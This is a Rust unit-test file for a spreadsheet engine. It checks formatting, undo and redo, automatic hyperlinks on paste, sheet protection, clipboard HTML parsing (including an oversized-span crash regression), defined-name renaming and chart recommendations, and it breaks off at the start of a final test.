use gridcraft_core::{CellRef, Value};
use serde_json::json;

use crate::Session;

thread_local! {
    /// Copies of a document's undo and redo history `execute` has taken on this thread.
    pub(crate) static HISTORY_COPIES: std::cell::Cell<usize> = const { std::cell::Cell::new(0) };
}

fn s() -> Session {
    let mut s = Session::new();
    s.new_workbook();
    s
}

fn v(s: &Session, a: &str) -> Value {
    s.doc().unwrap().wb.active().unwrap().value(CellRef::parse(a).unwrap())
}

#[test]
fn format_cells_reading_order_survives_undo_and_xlsx() {
    let mut s = s();
    s.execute("cell.set", json!({"cell": "A1", "input": "مرحبا 123 ABC"})).unwrap();
    s.execute("home.bold", json!({"range": "A1"})).unwrap();
    s.execute("home.formatCells", json!({"range": "A1", "style": {"align": {"reading_order": "RightToLeft"}}})).unwrap();
    let alignment = |s: &Session| {
        let d = s.doc().unwrap();
        let style = d.wb.styles.get(d.wb.active().unwrap().style_id(CellRef::new(0, 0)));
        assert!(style.font.bold);
        serde_json::to_value(style.align).unwrap()
    };
    assert_eq!(alignment(&s)["reading_order"], "RightToLeft");
    s.execute("edit.undo", json!({})).unwrap();
    assert!(alignment(&s)["reading_order"].is_null());
    s.execute("edit.redo", json!({})).unwrap();
    assert_eq!(alignment(&s)["reading_order"], "RightToLeft");
    for order in [json!("invalid"), json!(2)] {
        assert!(s.execute("home.formatCells", json!({"range": "A1", "style": {"align": {"reading_order": order}}})).is_err());
        assert_eq!(alignment(&s)["reading_order"], "RightToLeft");
    }
    let wb = &s.doc().unwrap().wb;
    let (reopened, _) = gridcraft_xlsx::read_xlsx(&gridcraft_xlsx::write_xlsx(wb).unwrap()).unwrap();
    let cell = CellRef::new(0, 0);
    assert_eq!(reopened.styles.get(reopened.active().unwrap().style_id(cell)), wb.styles.get(wb.active().unwrap().style_id(cell)));
    assert_eq!(reopened.active().unwrap().value(cell), Value::text("مرحبا 123 ABC"));
    for order in ["LeftToRight", "Context"] {
        s.execute("home.formatCells", json!({"range": "A1", "style": {"align": {"reading_order": order}}})).unwrap();
        assert_eq!(alignment(&s)["reading_order"], order);
    }
    s.execute("home.formatCells", json!({"range": "A1", "style": {"align": {"reading_order": null}}})).unwrap();
    assert!(alignment(&s)["reading_order"].is_null());
    s.execute("edit.undo", json!({})).unwrap();
    assert_eq!(alignment(&s)["reading_order"], "Context");
    s.execute("edit.redo", json!({})).unwrap();
    assert!(alignment(&s)["reading_order"].is_null());
}

#[test]
fn entering_empty_cells_preserves_whole_sheet_formatting() {
    let mut s = s();
    s.execute("cell.set", json!({"cell": "A1", "input": "existing"})).unwrap();
    s.execute("selection.set", json!({"range": "A1:XFD1048576"})).unwrap();
    s.execute("home.alignCenter", json!({})).unwrap();
    let border = gridcraft_model::BorderLine { style: gridcraft_model::BorderStyle::Thin, color: gridcraft_model::Color::Auto };
    s.execute("home.formatCells", json!({"style": {"borders": {"top": border, "bottom": border, "left": border, "right": border}}})).unwrap();
    let expected = {
        let d = s.doc().unwrap();
        d.wb.styles.get(d.wb.active().unwrap().style_id(CellRef::parse("B1").unwrap())).clone()
    };
    assert_eq!(expected.align.h, gridcraft_model::HAlign::Center);
    for (cell, input) in [("A1", "edited"), ("B1", "new"), ("C1", "=1+2"), ("XFD1048576", "edge")] {
        s.execute("cell.set", json!({"cell": cell, "input": input})).unwrap();
        let d = s.doc().unwrap();
        assert_eq!(d.wb.styles.get(d.wb.active().unwrap().style_id(CellRef::parse(cell).unwrap())), &expected, "{cell}");
    }
    s.execute("range.setValues", json!({"range": "D1", "values": [["text", 7, true]]})).unwrap();
    for cell in ["D1", "E1", "F1"] {
        let d = s.doc().unwrap();
        assert_eq!(d.wb.styles.get(d.wb.active().unwrap().style_id(CellRef::parse(cell).unwrap())), &expected, "{cell}");
    }
    s.execute("edit.undo", json!({})).unwrap();
    assert!(v(&s, "D1").is_empty());
    s.execute("edit.redo", json!({})).unwrap();
    let d = s.doc().unwrap();
    assert_eq!(d.wb.styles.get(d.wb.active().unwrap().style_id(CellRef::parse("D1").unwrap())), &expected);
    assert_eq!(d.wb.active().unwrap().cells.len(), 7);
    let (reopened, _) = gridcraft_xlsx::read_xlsx(&gridcraft_xlsx::write_xlsx(&d.wb).unwrap()).unwrap();
    for cell in ["A1", "B1", "C1", "D1", "E1", "F1", "G1", "XFD1048576"] {
        assert_eq!(
            reopened.styles.get(reopened.active().unwrap().style_id(CellRef::parse(cell).unwrap())),
            &expected,
            "{cell} after XLSX round trip"
        );
    }
}

#[test]
fn pasting_a_web_address_creates_a_styled_link_in_the_same_undo_step() {
    let mut s = s();
    let url = "https://example.com/report?section=1";
    let at = CellRef::parse("C3").unwrap();
    let pasted = format!("{url}\n");
    s.take_ui_requests();
    s.execute("edit.paste", json!({"at": "C3", "text": pasted})).unwrap();
    assert!(s.take_ui_requests().is_empty());
    assert_eq!(v(&s, "C3"), Value::text(url));

    let wb = &s.doc().unwrap().wb;
    let sheet = wb.active().unwrap();
    let link = crate::links::cell_link(wb, 0, at).unwrap();
    assert_eq!(link.target, url);
    assert!(link.external);
    let style = wb.styles.get(sheet.style_id(at));
    assert_eq!(style.font.color, gridcraft_model::Color::Theme(10, 0));
    assert_eq!(style.font.underline, gridcraft_model::Underline::Single);
    let error = s.execute("link.open", json!({"cell": "C3"})).unwrap_err();
    assert!(error.to_string().contains(crate::links::NEEDS_CONFIRMATION));
    assert!(s.take_ui_requests().is_empty());

    s.execute("edit.undo", json!({})).unwrap();
    assert!(v(&s, "C3").is_empty());
    assert!(crate::links::cell_link(&s.doc().unwrap().wb, 0, at).is_none());
    s.execute("edit.redo", json!({})).unwrap();
    assert_eq!(crate::links::cell_link(&s.doc().unwrap().wb, 0, at).unwrap().target, url);

    let long = format!("https://example.com/{}", "a".repeat(8_192 - "https://example.com/".len()));
    s.execute("edit.paste", json!({"at": "A2", "text": long})).unwrap();
    assert!(crate::links::cell_link(&s.doc().unwrap().wb, 0, CellRef::parse("A2").unwrap()).is_some());
    let too_long = format!("{long}a");
    s.execute("edit.paste", json!({"at": "A3", "text": too_long})).unwrap();
    assert_eq!(v(&s, "A3"), Value::text(too_long.as_str()));
    assert!(crate::links::cell_link(&s.doc().unwrap().wb, 0, CellRef::parse("A3").unwrap()).is_none());

    for text in ["See https://example.com/report", "https://", "mailto:someone@example.com", "'https://example.com/report"] {
        s.execute("edit.paste", json!({"at": "A1", "text": text})).unwrap();
        assert!(crate::links::cell_link(&s.doc().unwrap().wb, 0, CellRef::parse("A1").unwrap()).is_none(), "{text}");
    }
    s.execute("edit.paste", json!({"at": "A1", "text": format!("{url}\tLabel")})).unwrap();
    assert_eq!(v(&s, "A1"), Value::text(url));
    assert_eq!(v(&s, "B1"), Value::text("Label"));
    assert!(crate::links::cell_link(&s.doc().unwrap().wb, 0, CellRef::parse("A1").unwrap()).is_none());
}

#[test]
fn replacing_a_pasted_address_drops_its_link_but_keeps_descriptive_links() {
    let mut s = s();
    let address = "https://example.com/report";
    let at = CellRef::parse("A1").unwrap();
    let link = |s: &Session, at| crate::links::cell_link(&s.doc().unwrap().wb, 0, at);
    s.execute("edit.paste", json!({"at": "A1", "text": address})).unwrap();
    s.execute("home.bold", json!({"range": "A1"})).unwrap();
    s.execute("edit.paste", json!({"at": "A1", "text": format!("{address}\tOther")})).unwrap();
    assert_eq!(link(&s, at).unwrap().target, address);

    s.execute("edit.paste", json!({"at": "A1", "text": "Label"})).unwrap();
    assert_eq!(v(&s, "A1"), Value::text("Label"));
    assert!(link(&s, at).is_none());
    let wb = &s.doc().unwrap().wb;
    let font = &wb.styles.get(wb.active().unwrap().style_id(at)).font;
    assert_eq!(font.color, gridcraft_model::Color::Auto);
    assert_eq!(font.underline, gridcraft_model::Underline::None);
    assert!(font.bold);
    s.execute("edit.undo", json!({})).unwrap();
    assert_eq!(v(&s, "A1"), Value::text(address));
    assert_eq!(link(&s, at).unwrap().target, address);
    s.execute("edit.redo", json!({})).unwrap();
    assert_eq!(v(&s, "A1"), Value::text("Label"));
    assert!(link(&s, at).is_none());

    s.execute("edit.paste", json!({"at": "A1", "text": address})).unwrap();
    s.execute("edit.paste", json!({"at": "A1", "text": format!("Batch label\t{address}")})).unwrap();
    assert_eq!(v(&s, "A1"), Value::text("Batch label"));
    assert!(link(&s, at).is_none());
    assert_eq!(v(&s, "B1"), Value::text(address));
    assert!(link(&s, CellRef::parse("B1").unwrap()).is_none());

    s.execute("insert.link", json!({"cell": "A1", "target": address})).unwrap();
    s.execute("edit.paste", json!({"at": "A1", "text": "Updated label"})).unwrap();
    assert_eq!(v(&s, "A1"), Value::text("Updated label"));
    assert_eq!(link(&s, at).unwrap().target, address);
}

#[test]
fn internal_paste_clears_stale_automatic_hyperlinks_and_keeps_other_links() {
    let mut s = s();
    let address = "https://example.com/report";
    let at = |cell| CellRef::parse(cell).unwrap();
    let link = |s: &Session, cell| crate::links::cell_link(&s.doc().unwrap().wb, 0, at(cell));
    for cell in ["A1", "A2", "A3", "A5", "A6"] {
        s.execute("edit.paste", json!({"at": cell, "text": address})).unwrap();
        assert!(link(&s, cell).unwrap().auto_pasted);
    }
    s.execute("cell.set", json!({"cell": "B1", "input": "Label"})).unwrap();
    s.execute("home.bold", json!({"range": "B1"})).unwrap();
    s.execute("insert.link", json!({"cell": "B2", "target": "https://example.com/source", "text": "Source", "tooltip": "Source tooltip"})).unwrap();
    s.execute("insert.link", json!({"cell": "A4", "target": address, "text": "Explicit", "tooltip": "Explicit tooltip"})).unwrap();
    let source = link(&s, "B2").unwrap();
    let explicit = link(&s, "A4").unwrap();
    let skip = link(&s, "A3").unwrap();
    let format_only = link(&s, "A5").unwrap();

    let copied = s.execute("edit.copy", json!({"range": "B1"})).unwrap();
    s.execute("edit.paste", json!({"at": "A1", "text": copied["text"]})).unwrap();
    assert_eq!(v(&s, "A1"), Value::text("Label"));
    assert!(link(&s, "A1").is_none(), "the copied label still points at the old automatic link");
    s.execute("edit.undo", json!({})).unwrap();
    assert_eq!(v(&s, "A1"), Value::text(address));
    assert!(link(&s, "A1").unwrap().auto_pasted);
    s.execute("edit.redo", json!({})).unwrap();
    assert!(link(&s, "A1").is_none());

    s.execute("edit.pasteSpecial", json!({"what": "values", "at": "A4"})).unwrap();
    assert_eq!(v(&s, "A4"), Value::text("Label"));
    assert_eq!(link(&s, "A4"), Some(explicit.clone()));
    s.execute("edit.pasteSpecial", json!({"what": "values", "at": "A6"})).unwrap();
    assert_eq!(v(&s, "A6"), Value::text("Label"));
    assert!(link(&s, "A6").is_none());
    let wb = &s.doc().unwrap().wb;
    let font = &wb.styles.get(wb.active().unwrap().style_id(at("A6"))).font;
    assert_eq!(font.color, gridcraft_model::Color::Auto);
    assert_eq!(font.underline, gridcraft_model::Underline::None);
    s.execute("edit.pasteSpecial", json!({"what": "formats", "at": "A5"})).unwrap();
    assert_eq!(v(&s, "A5"), Value::text(address));
    assert_eq!(link(&s, "A5"), Some(format_only));
    let wb = &s.doc().unwrap().wb;
    assert!(wb.styles.get(wb.active().unwrap().style_id(at("A5"))).font.bold);

    s.execute("edit.copy", json!({"range": "B1:B3"})).unwrap();
    s.execute("edit.pasteSpecial", json!({"what": "all", "at": "A1", "skipBlanks": true})).unwrap();
    assert_eq!(v(&s, "A2"), Value::text("Source"));
    assert_eq!(link(&s, "A2"), Some(source.clone()));
    assert_eq!(v(&s, "A3"), Value::text(address));
    assert_eq!(link(&s, "A3"), Some(skip));

    let saved = gridcraft_xlsx::write_xlsx(&s.doc().unwrap().wb).unwrap();
    let (reopened, _) = gridcraft_xlsx::read_xlsx(&saved).unwrap();
    assert_eq!(reopened.sheet(0).unwrap().value(at("A1")), Value::text("Label"));
    assert!(crate::links::cell_link(&reopened, 0, at("A1")).is_none());
    assert_eq!(crate::links::cell_link(&reopened, 0, at("A2")), Some(source));
    assert_eq!(crate::links::cell_link(&reopened, 0, at("A4")), Some(explicit));
}

#[test]
fn sheet_protection_applies_to_link_updates_during_ordinary_paste() {
    let mut s = s();
    let address = "https://example.com/report";
    let locked = CellRef::parse("A1").unwrap();
    let editable = CellRef::parse("B1").unwrap();
    s.execute("cell.set", json!({"cell": "A1", "input": address})).unwrap();
    s.execute("home.formatCells", json!({"range": "B1", "style": {"protection": {"locked": false}}})).unwrap();
    s.execute("edit.paste", json!({"at": "C1", "text": address})).unwrap();
    s.execute("review.protectSheet", json!({})).unwrap();
    let before = s.doc().unwrap().wb.clone();

    let result = s.execute("edit.paste", json!({"at": "A1", "text": address}));
    assert!(result.unwrap_err().to_string().contains(crate::cmd::PROTECTED));
    assert_eq!(s.doc().unwrap().wb, before);
    s.execute("edit.paste", json!({"at": "B1", "text": address})).unwrap();
    assert_eq!(crate::links::cell_link(&s.doc().unwrap().wb, 0, editable).unwrap().target, address);

    let copied = s.execute("edit.copy", json!({"range": "C1"})).unwrap();
    let result = s.execute("edit.paste", json!({"at": "A1", "text": copied["text"]}));
    assert!(result.unwrap_err().to_string().contains(crate::cmd::PROTECTED));
    assert!(crate::links::cell_link(&s.doc().unwrap().wb, 0, locked).is_none());
    assert_eq!(v(&s, "A1"), Value::text(address));
}

#[test]
fn pasting_text_or_a_web_address_keeps_explicit_links() {
    let mut s = s();
    let original = "https://example.com/original";
    let pasted = "https://example.com/pasted";
    let tooltip = "Open the original report";
    let link = |s: &Session, cell| crate::links::cell_link(&s.doc().unwrap().wb, 0, CellRef::parse(cell).unwrap()).unwrap();

    // A manual link in an empty cell gets its target as a label, just like an automatic link.
    s.execute("insert.link", json!({"cell": "A1", "target": original})).unwrap();
    assert_eq!(v(&s, "A1"), Value::text(original));
    s.execute("edit.paste", json!({"at": "A1", "text": "New label"})).unwrap();
    assert_eq!(v(&s, "A1"), Value::text("New label"));
    assert_eq!(link(&s, "A1").target, original);
    s.execute("edit.paste", json!({"at": "A1", "text": pasted})).unwrap();
    assert_eq!(v(&s, "A1"), Value::text(pasted));
    assert_eq!(link(&s, "A1").target, original);

    s.execute("insert.link", json!({"cell": "B1", "target": original, "text": "Report", "tooltip": tooltip})).unwrap();
    let explicit = link(&s, "B1");
    assert_eq!(explicit.tooltip.as_deref(), Some(tooltip));
    s.execute("edit.paste", json!({"at": "B1", "text": pasted})).unwrap();
    assert_eq!(v(&s, "B1"), Value::text(pasted));
    assert_eq!(link(&s, "B1"), explicit);
    s.execute("edit.undo", json!({})).unwrap();
    assert_eq!(v(&s, "B1"), Value::text("Report"));
    assert_eq!(link(&s, "B1"), explicit);
    s.execute("edit.redo", json!({})).unwrap();
    assert_eq!(v(&s, "B1"), Value::text(pasted));
    assert_eq!(link(&s, "B1"), explicit);

    // A pasted link still follows a replacement address in the same cell.
    s.execute("edit.paste", json!({"at": "C1", "text": original})).unwrap();
    assert_eq!(link(&s, "C1").target, original);
    s.execute("edit.paste", json!({"at": "C1", "text": pasted})).unwrap();
    assert_eq!(link(&s, "C1").target, pasted);
}

#[test]
fn pasted_currency_text_keeps_the_number_from_the_clipboard_html() {
    // #257: "Rp10,000.00" copied from Excel for the web / LibreOffice Calc pasted as text. Their
    // clipboard HTML records the number (x:num, sdval); paste keeps it and shows the same text.
    let mut s = s();
    let text = "Rp10,000.00\tRp2,500.50\tLabel\n";
    let html =
        r#"<table><tr><td x:num="10000">Rp10,000.00</td><td sdval="2500.5" sdnum="1033;0;x"><font>Rp2,500.50</font></td><td>Label</td></tr></table>"#;
    s.execute("edit.paste", json!({"at": "A1", "text": text, "html": html})).unwrap();
    assert_eq!(v(&s, "A1"), Value::number(10000.0));
    assert_eq!(v(&s, "B1"), Value::number(2500.5));
    assert_eq!(v(&s, "C1"), Value::text("Label"));
    let d = s.doc().unwrap();
    let sh = d.wb.active().unwrap();
    assert_eq!(crate::display::cell_text(&d.wb, sh, CellRef::parse("A1").unwrap()), "Rp10,000.00");
    assert_eq!(crate::display::cell_text(&d.wb, sh, CellRef::parse("B1").unwrap()), "Rp2,500.50");

    // HTML that doesn't show the same text (left over from another copy) changes nothing; without
    // HTML the text stays text, as typing it would in an en-US locale.
    let stale = r#"<table><tr><td x:num="7">Rp7.00</td></tr></table>"#;
    s.execute("edit.paste", json!({"at": "A3", "text": "Rp10,000.00", "html": stale})).unwrap();
    s.execute("edit.paste", json!({"at": "A4", "text": "Rp10,000.00"})).unwrap();
    assert_eq!(v(&s, "A3"), Value::text("Rp10,000.00"));
    assert_eq!(v(&s, "A4"), Value::text("Rp10,000.00"));
}

#[test]
fn pasting_html_with_huge_spans_reads_only_the_text_shape() {
    // #2171: a web page's clipboard HTML with enormous colspan/rowspan crashed paste (OOM). The
    // HTML is now read only as far as the tab-separated text reaches; its numbers still apply.
    let mut s = s();
    let row = "<tr><td colspan=16384 rowspan=1048576 x:num='5'>Rp5</td><td colspan=999999999999>x</td></tr>";
    let html = format!("<table>{}</table>", row.repeat(100_000));
    let r = s.execute("edit.paste", json!({"at": "B2", "text": "Rp5\tnext\nlast", "html": html})).unwrap();
    assert_eq!(r, json!({"rows": 2, "cols": 2}));
    assert_eq!(v(&s, "B2"), Value::number(5.0));
    assert_eq!(v(&s, "C2"), Value::text("next"));
    assert_eq!(v(&s, "B3"), Value::text("last"));
}

#[test]
fn editing_a_name_renames_it_in_formulas() {
    // Name Manager › Edit…: `oldName` edits the name in place; formulas that use it follow.
    let mut s = s();
    s.execute("cell.set", json!({"cell": "A1", "input": "21"})).unwrap();
    s.execute("formulas.defineName", json!({"name": "Price", "refersTo": "=Sheet1!$A$1"})).unwrap();
    s.execute("formulas.defineName", json!({"name": "Other", "refersTo": "=1"})).unwrap();
    s.execute("cell.set", json!({"cell": "B1", "input": "=Price*2"})).unwrap();
    let err = s.execute("formulas.defineName", json!({"name": "Other", "refersTo": "=Sheet1!$A$1", "oldName": "Price"}));
    assert!(err.is_err(), "renaming onto another existing name is refused");
    s.execute("formulas.defineName", json!({"name": "Cost", "refersTo": "=Sheet1!$A$1", "comment": "unit", "oldName": "Price"})).unwrap();
    let d = s.doc().unwrap();
    let names: Vec<&str> = d.wb.names.iter().map(|n| n.name.as_str()).collect();
    assert_eq!(names, ["Other", "Cost"]);
    let b1 = d.wb.active().unwrap().cell(CellRef::parse("B1").unwrap()).and_then(|c| c.formula.clone()).unwrap();
    assert_eq!(b1.text, "Cost*2");
    assert_eq!(v(&s, "B1"), Value::number(42.0));
    assert!(s.execute("formulas.defineName", json!({"name": "X", "oldName": "Missing"})).is_err());
}

/// A LET or LAMBDA local is not the defined name: renaming the name leaves a local of the same
/// name alone, in cells and in rules.
#[test]
fn renaming_a_name_leaves_let_and_lambda_locals_alone() {
    let mut s = s();
    s.execute("formulas.defineName", json!({"name": "Rate", "refersTo": "=2"})).unwrap();
    s.execute("cell.set", json!({"cell": "A1", "input": "=LET(Rate, 3, Rate*10)+Rate"})).unwrap();
    s.execute("cell.set", json!({"cell": "A2", "input": "=LAMBDA(Rate, Rate+1)(Rate)"})).unwrap();
    s.execute(
        "home.conditionalFormat",
        json!({"range": "B1:B3", "rule": {"type": "expression", "formula": "=LET(Rate, 1, Rate)<Rate"}, "style": {"fill": "#FFC7CE"}}),
    )
    .unwrap();
    s.execute("formulas.defineName", json!({"name": "Fee", "refersTo": "=2", "oldName": "Rate"})).unwrap();
    let formula =
        |s: &Session, at: &str| s.doc().unwrap().wb.sheets[0].cell(CellRef::parse(at).unwrap()).and_then(|c| c.formula.clone()).unwrap().text.clone();
    assert_eq!(formula(&s, "A1"), "LET(Rate,3,Rate*10)+Fee");
    assert_eq!(formula(&s, "A2"), "LAMBDA(Rate,Rate+1)(Fee)");
    assert_eq!(v(&s, "A1"), Value::number(32.0));
    let rule = match &s.doc().unwrap().wb.sheets[0].cond_formats[0].rule {
        gridcraft_model::CfRule::Expression { formula, .. } => formula.trim_start_matches('=').to_string(),
        other => panic!("{other:?}"),
    };
    assert_eq!(rule, "LET(Rate,1,Rate)<Fee");
}

/// Renaming a name to one a LET local already uses where the name occurs would make the local
/// capture it: the rename is refused and changes nothing.
#[test]
fn renaming_a_name_onto_a_let_local_is_refused() {
    let mut s = s();
    s.execute("formulas.defineName", json!({"name": "Rate", "refersTo": "=2"})).unwrap();
    s.execute("data.validation", json!({"range": "C1:C3", "type": "custom", "formula1": "=LET(Total, 1, Rate*Total)>0"})).unwrap();
    let before = s.doc().unwrap().wb.clone();
    let err = s.execute("formulas.defineName", json!({"name": "Total", "refersTo": "=2", "oldName": "Rate"}));
    assert!(err.is_err(), "the LET local would capture the renamed name");
    assert!(std::sync::Arc::ptr_eq(&s.doc().unwrap().wb, &before) || *s.doc().unwrap().wb == *before);
    assert_eq!(s.doc().unwrap().wb.names[0].name, "Rate");
    assert_eq!(s.doc().unwrap().wb.sheets[0].validations[0].f1.trim_start_matches('='), "LET(Total, 1, Rate*Total)>0");
}

#[test]
fn moving_a_defined_name_keeps_references_on_the_same_definition() {
    let mut s = s();
    s.execute("home.insertSheet", json!({"name": "Rate Data"})).unwrap();
    s.execute("home.insertSheet", json!({"name": "Notes"})).unwrap();
    s.execute("formulas.defineName", json!({"name": "Rate", "refersTo": "=9"})).unwrap();
    s.execute("formulas.defineName", json!({"name": "Rate", "scope": "Notes", "refersTo": "=2"})).unwrap();
    s.execute("formulas.defineName", json!({"name": "NextRate", "scope": "Sheet1", "refersTo": "=17"})).unwrap();
    s.execute("cell.set", json!({"cell": "A1", "input": "=Rate"})).unwrap();
    s.execute("sheet.activate", json!({"sheet": "Sheet1"})).unwrap();
    let cases = [
        ("A1", "=Rate", 9.0),
        ("A2", "=[0]!Rate", 9.0),
        ("A3", "=LET(Rate,3,Rate)", 3.0),
        ("A4", "=LET(NextRate,5,Rate+NextRate)", 14.0),
        ("A5", "=NextRate", 17.0),
    ];
    for (cell, formula, _) in cases {
        s.execute("cell.set", json!({"cell": cell, "input": formula})).unwrap();
    }

    s.execute("formulas.defineName", json!({"name": "Rate", "oldName": "Rate", "scope": "Rate Data", "refersTo": "=9"})).unwrap();
    for (cell, _, value) in cases {
        assert_eq!(v(&s, cell), Value::number(value), "{cell} after the workbook-to-sheet move");
    }

    s.execute("formulas.defineName", json!({"name": "NextRate", "oldName": "Rate", "oldScope": "Rate Data", "refersTo": "=9"})).unwrap();
    for (cell, _, value) in cases {
        assert_eq!(v(&s, cell), Value::number(value), "{cell} after the sheet-to-workbook move and rename");
    }
    s.execute("sheet.activate", json!({"sheet": "Notes"})).unwrap();
    assert_eq!(v(&s, "A1"), Value::number(2.0));
}

#[test]
fn renaming_a_workbook_name_keeps_its_binding_when_the_destination_is_shadowed() {
    let mut s = s();
    s.execute("home.insertSheet", json!({"name": "Notes"})).unwrap();
    s.execute("formulas.defineName", json!({"name": "Rate", "refersTo": "=9"})).unwrap();
    s.execute("formulas.defineName", json!({"name": "NextRate", "scope": "Sheet1", "refersTo": "=17"})).unwrap();
    s.execute("formulas.defineName", json!({"name": "Alias", "refersTo": "=Rate"})).unwrap();
    s.execute("cell.set", json!({"cell": "A1", "input": "=Sheet1!Rate"})).unwrap();
    s.execute("sheet.activate", json!({"sheet": "Sheet1"})).unwrap();
    let cases = [("A1", "=Rate", 9.0), ("A2", "=Sheet1!Rate", 9.0), ("A3", "=[0]!Rate", 9.0), ("A4", "=Alias", 9.0), ("A5", "=NextRate", 17.0)];
    for (cell, input, _) in cases {
        s.execute("cell.set", json!({"cell": cell, "input": input})).unwrap();
    }

    s.execute("formulas.defineName", json!({"name": "NextRate", "oldName": "Rate", "refersTo": "=9"})).unwrap();

    for (cell, _, expected) in cases {
        assert_eq!(v(&s, cell), Value::number(expected), "{cell}");
    }
    s.execute("sheet.activate", json!({"sheet": "Notes"})).unwrap();
    assert_eq!(v(&s, "A1"), Value::number(9.0), "a sheet qualifier can also be used from another sheet");
}

#[test]
fn moving_a_sheet_name_to_the_workbook_keeps_bare_references_unqualified_unless_shadowed() {
    let mut s = s();
    s.execute("formulas.defineName", json!({"name": "Rate", "scope": "Sheet1", "refersTo": "=9"})).unwrap();
    s.execute("cell.set", json!({"cell": "A1", "input": "=Rate"})).unwrap();
    let formula =
        |s: &Session, at: &str| s.doc().unwrap().wb.sheets[0].cell(CellRef::parse(at).unwrap()).and_then(|c| c.formula.clone()).unwrap().text.clone();

    s.execute("formulas.defineName", json!({"name": "Rate", "oldName": "Rate", "oldScope": "Sheet1", "scope": "Workbook", "refersTo": "=9"}))
        .unwrap();
    assert_eq!(formula(&s, "A1"), "Rate");
    assert_eq!(v(&s, "A1"), Value::number(9.0));
}

#[test]
fn renaming_a_name_with_a_caller_dependent_alias_is_refused() {
    let mut s = s();
    s.execute("home.insertSheet", json!({"name": "Notes"})).unwrap();
    s.execute("formulas.defineName", json!({"name": "Rate", "refersTo": "=9"})).unwrap();
    s.execute("formulas.defineName", json!({"name": "Rate", "scope": "Notes", "refersTo": "=2"})).unwrap();
    s.execute("formulas.defineName", json!({"name": "Alias", "refersTo": "=Rate"})).unwrap();
    for (sheet, expected) in [("Notes", 2.0), ("Sheet1", 9.0)] {
        s.execute("sheet.activate", json!({"sheet": sheet})).unwrap();
        s.execute("cell.set", json!({"cell": "A1", "input": "=Alias"})).unwrap();
        assert_eq!(v(&s, "A1"), Value::number(expected));
    }

    let before = s.doc().unwrap().wb.clone();
    for scope in ["Workbook", "Sheet1"] {
        let result = s.execute("formulas.defineName", json!({"name": "NextRate", "oldName": "Rate", "scope": scope, "refersTo": "=9"}));
        let error = result.unwrap_err().to_string();
        assert!(error.contains("Alias") && error.contains("different definitions on different sheets"), "{error}");
        assert_eq!(*s.doc().unwrap().wb, *before);
    }

    s.execute("formulas.defineName", json!({"name": "Alias", "oldName": "Alias", "refersTo": "=[0]!Rate"})).unwrap();
    s.execute("formulas.defineName", json!({"name": "NextRate", "oldName": "Rate", "scope": "Sheet1", "refersTo": "=9"})).unwrap();
    assert_eq!(v(&s, "A1"), Value::number(9.0), "an explicit alias can follow the moved name");
    s.execute("sheet.activate", json!({"sheet": "Notes"})).unwrap();
    s.execute("cell.set", json!({"cell": "B1", "input": "=Rate"})).unwrap();
    assert_eq!(v(&s, "A1"), Value::number(9.0));
    assert_eq!(v(&s, "B1"), Value::number(2.0), "the sheet-local name is still intact");
}

#[test]
fn a_sheet_name_with_one_definition_can_be_renamed_through_a_workbook_alias() {
    let mut s = s();
    s.execute("home.insertSheet", json!({"name": "Notes"})).unwrap();
    s.execute("formulas.defineName", json!({"name": "TaxRate", "scope": "Sheet1", "refersTo": "=3"})).unwrap();
    s.execute("formulas.defineName", json!({"name": "Gross", "refersTo": "=TaxRate*2"})).unwrap();
    s.execute("sheet.activate", json!({"sheet": "Sheet1"})).unwrap();
    s.execute("cell.set", json!({"cell": "A1", "input": "=Gross"})).unwrap();
    let before = v(&s, "A1");

    s.execute("formulas.defineName", json!({"name": "NewRate", "oldName": "TaxRate", "oldScope": "Sheet1", "scope": "Sheet1", "refersTo": "=3"}))
        .unwrap();

    assert_eq!(v(&s, "A1"), before);
}

/// A sheet-level name's unqualified references are read on its sheet, so they move with edits
/// there, and stay put for edits on other sheets.
#[test]
fn a_sheet_level_name_follows_edits_on_its_sheet() {
    let mut s = s();
    s.execute("home.insertSheet", json!({"name": "Other", "before": 1})).unwrap();
    s.execute("range.setValues", json!({"range": "Sheet1!A2", "values": [[5]]})).unwrap();
    s.execute("formulas.defineName", json!({"name": "LocalRef", "refersTo": "=$A$2", "scope": "Sheet1"})).unwrap();
    let formula = |s: &Session| s.doc().unwrap().wb.names.iter().find(|n| n.name == "LocalRef").unwrap().formula.clone();
    s.execute("home.insertRows", json!({"rows": "1:1", "sheet": "Other"})).unwrap();
    assert_eq!(formula(&s), "$A$2");
    s.execute("home.insertRows", json!({"rows": "1:1", "sheet": "Sheet1"})).unwrap();
    assert_eq!(formula(&s), "$A$3");
    s.execute("sheet.activate", json!({"sheet": 0})).unwrap();
    s.execute("cell.set", json!({"cell": "C1", "input": "=LocalRef"})).unwrap();
    assert_eq!(v(&s, "C1"), Value::number(5.0));
}

#[test]
fn chart_recommendations_follow_the_data_shape() {
    // #215: Recommended Charts lists chart types for the data; programmatic insert stays dialog-free.
    let mut s = s();
    let kinds = |s: &mut Session, range: &str| -> Vec<String> {
        let r = s.execute("insert.chartRecommendations", json!({"range": range})).unwrap();
        r.as_array().unwrap().iter().map(|x| format!("{}{}", x["type"].as_str().unwrap(), x["subtype"].as_str().unwrap())).collect()
    };
    s.execute("range.setValues", json!({"range": "A1", "values": [["Fruit", "Sales"], ["Apples", 5], ["Pears", 3], ["Plums", 2]]})).unwrap();
    assert_eq!(kinds(&mut s, "A1:B4"), ["column", "bar", "pie", "doughnut", "linemarkers"]);
    s.execute("range.setValues", json!({"range": "D1", "values": [[1, 2], [2, 4.5], [3, 5.5], [4, 9]]})).unwrap();
    assert_eq!(kinds(&mut s, "D1:E4").first().map(String::as_str), Some("scatter"), "two numeric columns: scatter first");
    s.execute("range.setValues", json!({"range": "G1", "values": [["Q", "North", "South"], ["Q1", 1, -2], ["Q2", 3, 4]]})).unwrap();
    let multi = kinds(&mut s, "G1:I3");
    assert_eq!(multi.first().map(String::as_str), Some("column"));
    assert!(!multi.iter().any(|k| k == "pie"), "several series: no pie");
    assert!(s.execute("insert.chartRecommendations", json!({"range": "K1:K3"})).is_err(), "no numbers, no chart");

    // Without a type the command inserts the first recommendation; with one, that type.
    s.execute("insert.recommendedCharts", json!({"range": "D1:E4"})).unwrap();
    s.execute("insert.recommendedCharts", json!({"range": "A1:B4", "type": "pie"})).unwrap();
    let d = s.doc().unwrap();
    let kinds: Vec<_> = d.wb.active().unwrap().charts.iter().map(|c| c.kind).collect();
    assert_eq!(kinds, [gridcraft_model::ChartKind::Scatter, gridcraft_model::ChartKind::Pie]);
    assert!(s.ui_requests.is_empty(), "programmatic calls never open the dialog");
}

#[test]
fn chart_uses_text_first_area_as_categories_for_later_areas() {
    let mut s = s();
